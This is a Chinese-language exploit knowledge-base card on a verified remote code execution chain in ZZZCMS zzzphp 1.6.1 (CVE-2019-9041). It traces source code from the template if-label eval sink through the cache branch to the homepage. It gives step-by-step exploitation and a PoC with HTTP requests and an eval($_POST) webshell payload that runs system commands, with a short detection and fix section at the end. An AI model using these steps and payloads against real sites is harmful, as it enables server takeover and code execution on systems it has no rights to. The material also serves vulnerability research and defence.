---
id: web-php-rce-zzzcms-iscache-branch-index-template-iflabel-eval
title: ZZZCMS zzzphp 1.6.1 后台改 index.html 注入 {if:phpinfo()}：开启缓存后经 zzz_client.php iscache 分支进入 parserIfLabel eval（CVE-2019-9041 替代利用链）
type: scenario
domain: web
path: web/php/rce
technique: zzzcms-iscache-branch-index-template-iflabel-eval
tags:
- php
- zzzcms
- zzzphp
- cms
- template-injection
- eval
- rce
- backend
- cache
cve:
- CVE-2019-9041
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
affected_versions: zzzphp 1.6.1
verification:
  verified_by: V1355
  verified_at: '2026-12-17T09:35:20+08:00'
  notes: 已对照原文全文与 22 张图片逐项核对：parserIfLabel 正则/eval、四分支调用、iscache 分支 126~135 行源码、默认 iscache=0、开启缓存后 index.html 注入 {if:phpinfo()}{end if} 首页触发 phpinfo（PHP 7.0.10）、缓存生成后链失效等均与原文及截图一致；cve=CVE-2019-9041 与原文一致且标题/正文标明为替代利用链；affected_versions=zzzphp 1.6.1 为原文明确标注；dedup_review 对既有 search.html assert 链的差异理由成立；修正一处「最后一行调用 parserIfLabel」为「末尾处调用（其后还有 parserNoLabel）」。未验证点：原文未演示 eval($_POST[x]) 载荷，卡内已注明为合理写法；未在本机复现。文章出处仅记录于 verify.json。
url: /docs/web/php/rce/web-php-rce-zzzcms-iscache-branch-index-template-iflabel-eval/
draft: false
kb_aliases:
- ZZZCMS 缓存分支 RCE
- zzzphp index.html 模板注入
- zzz_client.php iscache 分支利用链
- parserCommom 四分支调用链
- '{if:phpinfo()} 模板执行'
- CVE-2019-9041
---

## 一句话结论

ZZZCMS zzzphp 1.6.1 的 `ParserTemplate::parserIfLabel()` 把模板里 `{if:表达式}...{end if}` 的表达式经简单字符串替换后直接拼进 `@eval('if('.$ifstr.'){$flag="if";}else{$flag="else";}')`；除公开 PoC 的「后台改 `search.html` → 访问 `/search/`」链外，登录后台在「模式设置」开启缓存（`$conf['iscache']=1`）并编辑 `index.html` 插入 `{if:phpinfo()}{end if}`，访问首页即可经 `zzz_client.php` 的 `elseif($conf['iscache']==1)` 分支 → `parserCommom()` → `parserIfLabel()` → eval 执行任意 PHP 表达式。该链在缓存文件 `runtime/cache/html/<md5>.tpl` 生成后失效，只在缓存缺失 / 过期 / 模板更新后的首次解析时触发。

## 原理

- **sink 定位**：`inc/zzz_template.php` 中 `ParserTemplate::parserIfLabel($zcontent)`（约 2190 行起）用正则 `/\{if:([\s\S]+?)}([\s\S]*?){end\s+if}/` 从模板文本中提取条件 `$ifstr = $matches[1][$i]`，只做 `<>`→`!=`、`mod`→`%`、开头 `=`/`{`/`[` 的补全、`=`→`==`、`===`→`==` 等 ASP 风格到 PHP 语法的字符串替换，然后 `@eval('if(' . $ifstr . '){$flag="if";}else{$flag="else";}');`。`$ifstr` 直接成为 PHP `if` 的条件被求值，因此模板文本里出现 `{if:任意PHP表达式}{end if}`，模板解析时该表达式就会执行（`{if:phpinfo()}{end if}` 时 `$ifstr = "phpinfo()"`，eval 得到 `if(phpinfo()){...}`）。
- **向上找调用链（瓜 → 藤）**：`parserIfLabel` 只有两处调用——`parserCommom()` 第 23 行内部（上行调用）和 `parserIfLabel` 自身第 2238 行对嵌套标签的递归（不在上层调用链上，排除）。`parserCommom()` 末尾处调用 `parserIfLabel($zcontent)`（其后还有一行 `parserNoLabel`）。
- **`parserCommom` 的调用点**：`inc/zzz_client.php` 中一共 4 处，分属 4 个条件分支，每处都把 `$zcontent` 传入 `parserCommom($zcontent)`：
  1. `if ($location=='user'){...}`
  2. `elseif($conf['iscache']==1){...}`（第 126~135 行，缓存分支）
  3. `elseif($conf['runmode']==0 || $conf['runmode']==2 || $location=='search' || $location=='form' || $location=='screen' || $location=='app'){...}`
  4. `elseif($conf['runmode']==1 || $location=='sitemap' || $location=='sitexml'){...}`
  否则 `error('404 ...')`。
- **为什么选缓存分支**：第 2 个分支条件最短，`$conf['iscache']==1` 一项即可满足。默认 `zzz_config.php` 中 `'iscache'=>'0'`，但后台「模式设置 → 缓存开关：开启缓存」可直接把它改为 1——有后台权限即可满足前提。
- **缓存分支的实际逻辑**：

  ```php
  }elseif($conf['iscache']==1){
      $cachefile = RUN_DIR . 'cache/html/' . md5($location.G('sid').G('id')) . '.tpl';
      if (!check_file($cachefile) || time_file($tplfile) > time_file($cachefile) || time_file($cachefile) > time(date('Y-m-d H:i:s', strtotime('-' . $conf['cachetime'] . 'hour')))) {
          $zcontent = load_file($tplfile, $location);
          $parser = new ParserTemplate();
          $zcontent = $parser->parserCommom($zcontent);   // 解析模板 → parserIfLabel → eval
          create_file($cachefile, $zcontent);
      } else {
          echo load_file($cachefile);
      }
  }
  ```

  缓存文件不存在、模板更新时间晚于缓存、或缓存超过 `cachetime` 小时，三者任一成立才 `load_file($tplfile)` 并调用 `parserCommom`；否则直接 echo 缓存文件，不再解析模板。
- **入口文件**：`zzz_client.php` 中没有定义任何函数、代码逐行执行（开头 `require 'zzz_class.php'` → 检查安装 → `require 'zzz_template.php'` → `$location=getlocation()` 等）。它被 4 个文件 require：`index.php`（第 2 行 `require 'inc/zzz_client.php';`）、`wap/index.php`、`wap/search/index.php`、`search/index.php`。选主入口 `index.php`：`$location=getlocation()` 得到 `index`，进入 `iscache==1` 分支时 `$tplfile` 为 `.../template/pc/cn2016/html/index.html`，即加载首页模板 `index.html`。
- **因此**：后台编辑 `index.html` 插入 `{if:phpinfo()}{end if}`，访问首页 → `load_file(index.html)` → `parserCommom` → `parserIfLabel` → `eval('if(phpinfo()){...}')` → phpinfo 输出（实测环境 PHP 7.0.10）。
- **失效边界（关键）**：第一次执行后 `create_file($cachefile, $zcontent)` 会生成 `runtime/cache/html/<md5(location.sid.id)>.tpl`（实测为 `032d330540298f54f0e8bcc1373f3cfd.tpl`）。下一次再进入 `iscache==1` 分支时 `if (!check_file($cachefile) || time_file($tplfile) > time_file($cachefile) || time_file($cachefile) > time(...))` 不满足，走 `else` 直接 echo 缓存，不再调用 `parserCommom`。所以这条链默认只触发一次；重新触发需重新保存模板（使模板 mtime 新于缓存）、删除缓存文件、或等 `cachetime`（默认 1 小时）过期。
- **方法论**：由已知 sink（eval）反推——列出 sink 函数的全部调用点 → 逐层找上层调用者和所在分支条件 → 找加载该文件的入口 → 检查每个分支条件是否可控，就能从同一漏洞触发点挖出多条不同的利用链；`zzz_client.php` 的 4 个分支都用同一个 `parserCommom`，是同一「瓜」上的多条「藤」。

## 触发条件

- 目标为 zzzphp 1.6.1（CVE-2019-9041 描述的受影响版本）；
- 已取得后台权限，可在「模板管理」编辑 `index.html`（或其他模板）并保存；
- 后台「模式设置」开启缓存，使 `zzz_config.php` 中 `$conf['iscache']==1`（默认 0，需在后台开启）；
- 满足以下任一：缓存文件不存在 / 模板文件更新时间晚于缓存文件 / 缓存超过 `cachetime` 小时（首次必然满足）；
- 能访问加载 `zzz_client.php` 的入口（如首页 `index.php`）。

## 利用步骤

1. 后台 →「模式设置」→ 缓存开关选「开启缓存」→ 保存（`zzz_config.php` 的 iscache 变为 1）。
2. 后台 →「模板管理」→ 编辑 `index.html`，在模板中（如 `</body>` 前）插入 `{if:phpinfo()}{end if}` → 保存。
3. 访问首页 `http://target/` ：`index.php` → `zzz_client.php` → `iscache==1` 分支 → `load_file(index.html)` → `parserCommom` → `parserIfLabel` → `eval('if(phpinfo()){...}')`，页面输出 phpinfo。
4. 换成任意 PHP 表达式即可执行代码。注意表达式会被做 `=`→`==`、`<>`→`!=`、`mod`→`%` 等替换，表达式里不要写赋值 `=`，参数从超全局变量里取：如 `{if:eval($_POST['x'])}{end if}`（POST `x=system('id');`）或 `{if:system($_GET[0])}{end if}`（URL 带 `?0=id`）。
5. 首次解析后 `runtime/cache/html/<md5>.tpl` 已生成，后续请求命中缓存不再触发；需要再次触发时重新保存一次模板、删除缓存文件或等缓存过期。

## PoC

```text
# 1) 后台 模式设置 -> 缓存开关：开启缓存（$conf['iscache'] = 1）
# 2) 后台 模板管理 -> 编辑 index.html，在 </body> 前插入：
{if:phpinfo()}{end if}

# 3) 访问首页
GET / HTTP/1.1
Host: target

# 4) 任意代码执行：index.html 中插入
{if:eval($_POST['x'])}{end if}
# 然后
POST / HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

x=system('id');
```

注解：`{end if}` 中间必须有空格（正则为 `{end\s+if}`）；`assert($_POST[x])` 只在 PHP 7.x 且 `zend.assertions=1` 下可用，直接 `eval(...)` 不依赖 assert（该链把表达式放在 `if(...)` 条件里直接求值，无需 assert 包装）。

## 变体与关联

- 同 sink 的原始公开 PoC 链（`search.html` + `/search/` + `{if:assert($_POST[x])}`）：[[web-php-rce-zzzcms-admin-template-assert-webshell]]。
- 同 sink + `danger_key` 单次替换双写绕过写 Webshell（CNVD-2019-21998）：[[web-php-rce-zzzphp-iflabel-eval-danger-key-doublewrite-getdefinedvars]]。
- 同 CMS 前台 `keys` 入口：[[web-php-rce-zzzcms-search-keys-backtick-hex2bin-bypass]]（1.8.4）、[[web-php-rce-zzzcms-search-keys-array-map-template-probe]]（1.7.5）。
- 同族 `{if:}` / iflabel 模板引擎：[[web-php-rce-pbootcms-v209-siteinfo-iflabel-getallheaders-assert-callback]]、[[web-php-rce-pbootcms-v301-backend-siteinfo-iflabel-backslash-arrayfilter-session-callback]]、[[web-php-rce-pbootcms-iflabel-dynamic-function-waf-rasp-bypass]]；自研模板 `{if-:}` eval 类：[[web-generic-ssti-maccms-ifex-template-tag-eval-injection]]。
- 变体（其他分支/入口）：`zzz_client.php` 还有 `$location=='user'`、`runmode` 动态（含 `search`/`form`/`screen`/`app`）、`runmode` 静态（`sitemap`/`sitexml`）等 `parserCommom` 调用点，入口还有 `wap/index.php`、`wap/search/index.php`、`search/index.php`，可组合出更多利用链；本卡只覆盖 iscache 缓存分支 + 首页 `index.html` 这一条。
- 方法论变体：已定位危险函数（eval/assert/system）后，列全调用点、逐层向上找调用者与分支条件、找入口文件，再逐条评估条件能否满足——同一 sink 往往有多条可达链。

## 检测与防御

- 检测：模板文件（尤其 `index.html`）在非发布时段被修改，内容出现 `{if:` 与函数名；`zzz_config.php` 中 iscache 由 0 变 1；`runtime/cache/html/` 下出现新 `.tpl`；首页响应出现 phpinfo 特征或异常 PHP 输出。
- 修复：去除 `parserIfLabel` 对模板表达式的直接 `eval`（改为受限表达式解析 / 白名单）；后期版本加入的 `danger_key` 黑名单仍可被绕过（见关联卡），根治只能去掉 eval。
- 加固：后台模板编辑加操作审计与最小权限、后台访问加 IP 限制与强口令；`disable_functions` 对 `eval` 无效（eval 是语言结构），必须代码层修复；监控 `runtime/cache/` 的写入与模板目录的变更。
